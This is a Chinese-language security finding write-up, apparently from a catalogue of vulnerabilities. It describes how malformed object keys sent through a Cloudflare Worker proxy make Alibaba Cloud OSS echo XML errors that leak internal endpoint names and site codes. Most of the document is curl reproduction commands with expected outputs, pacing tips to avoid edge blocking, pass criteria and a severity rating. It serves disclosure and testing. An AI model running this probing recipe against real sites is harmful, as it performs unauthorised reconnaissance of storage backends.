# Cloudflare Worker 前置 /hall/ → 阿里云 OSS：畸形对象键触发上游 XML 错误体原样回显

## 0. 适用面
站点用 Cloudflare Worker/边缘把 `/hall/`、`/fapage/sd/` 等前缀按“对象键”直通阿里云 OSS（响应头含 `x-oss-object-type: Normal`），且 Worker 不拦截 OSS 的 4xx 错误体。向代理路径投递畸形对象键（超长 / 非法 UTF-8），OSS 返回的 `application/xml` 错误体会经边缘原样回传，泄露内部 OSS 端点 HostId、RequestId、EC 与完整 ObjectName。

同一 `/hall/` 前缀通常还挂着匿名可读的预渲染快照池（`version_v2.json` → `/currency/USDT/language/en.json` → AES-128-ECB 解密）；该部分完整方法见同库 id 1082 `wg-hall-version-v2-prerender-snapshot-anon-config-leak`，本条只记“OSS 错误面”这个增量。

## 1. 前置
- 目标可达，无需账号/Cookie，全程只读 GET。
- 走 Cloudflare，建议 `--http1.1`，逐请求间隔 ≥40s（否则边缘 RST / TLS EOF）。
- 只观测错误体，**不向泄露出来的内部主机发起任何请求**。

## 2. 复现（三条变体 + 两条阴性）

```bash
T=https://<TARGET>
UA="$ARTEX_UA"

# V1 超长对象键（8192 字节 A）
KEY=$(python3 -c "print('A'*8192)")
curl -sS --http1.1 -A "$UA" -D v1.hdr "$T/hall/$KEY?t=$(date +%s)" -o v1.bin
# 期望: HTTP 400, Content-Type: application/xml, x-oss-ec: 0016-00000003,
#       body 含 <Code>InvalidObjectName</Code>
#            + <HostId>web-al-oss-<sitecode>.scf777.net</HostId>
#            + <ObjectName>hall/AAAA…</ObjectName>
#            + <EC>0016-00000003</EC>

# V2 超长前缀键（2900 字节 A + .json）
KEY2=$(python3 -c "print('A'*2900)")
curl -sS --http1.1 -A "$UA" -D v2.hdr "$T/fapage/sd/$KEY2.json" -o v2.bin
# 期望: HTTP 400 + 同款 InvalidObjectName + 同一 HostId

# V3 非法 UTF-8
curl -sS --http1.1 -A "$UA" -D v3.hdr "$T/hall/%FF%FE" -o v3.bin
# 期望: HTTP 400, <Code>InvalidArgument</Code>
#       “The characters encoding must be utf-8.” + 同一 HostId

# N1 阴性：不存在的普通键 → 404 + x-oss-object-type: Normal + 310B 静态壳
curl -sS --http1.1 -A "$UA" -D n1.hdr "$T/hall/ctrl-7f3a9b" -o n1.bin
# 期望 404、content-md5: 78iLjPSGQ6l33ujr7lquPg==
#      （即 md5 efc88b8cf48643a977dee8ebee5aae3e 的 base64）

# N2 阴性：CF 自身拒绝的畸形 URI → 400 纯 HTML，无任何 x-oss-* 头
curl -sS --http1.1 -A "$UA" -D n2.hdr  "$T/hall/%zz" -o n2.bin
curl -sS --http1.1 -A "$UA" -D n2b.hdr "$T/hall/%00" -o n2b.bin
# 期望 400/155B HTML, Server: cloudflare, 无 x-oss-*
```

## 3. 判据（缺一不算）
1) 响应 400 且 `Content-Type: application/xml`（不是 HTML）。
2) body 含 `<Error><Code>InvalidObjectName</Code>` 或 `InvalidArgument`。
3) 同时出现 `<HostId>…</HostId>`（内部 OSS 端点）与 `<RequestId>`。
4) 阴性对照成立：普通不存在键回 404 + `x-oss-object-type: Normal`；`%zz`/`%00` 被 Cloudflare 400 纯 HTML 拦掉、无 `x-oss-*` —— 证明 400 XML 来自 OSS 而不是边缘。

## 4. 失败原因
- **全是 CF 400 HTML**：畸形字符被边缘先拒，改用“合法字符 + 超长”这一路（V1/V2）。
- **404 且 310B**：键合法、只是对象不存在，没有进错误分支。
- **前缀不对**：先确认目标哪个前缀挂 OSS（看响应头 `x-oss-object-type` / `x-oss-request-id`），常见 `/hall/`、`/fapage/sd/`、`/cocos/`。
- **TLS EOF / RST**：降 `--http1.1`、拉开间隔、重试 1–2 次。

## 5. 影响与定级
泄露内部对象存储端点命名与租户编号（HostId 中的 sitecode 与匿名可解配置的 `siteCode` 一致），可作为定向验证存储后端的锚点；错误体还完整回显用户可控 ObjectName。未泄露 AK/SK、桶名或对象数据 → 该面定 low；若与同前缀匿名快照配置泄露（id 1082）合并评估，整体按 medium。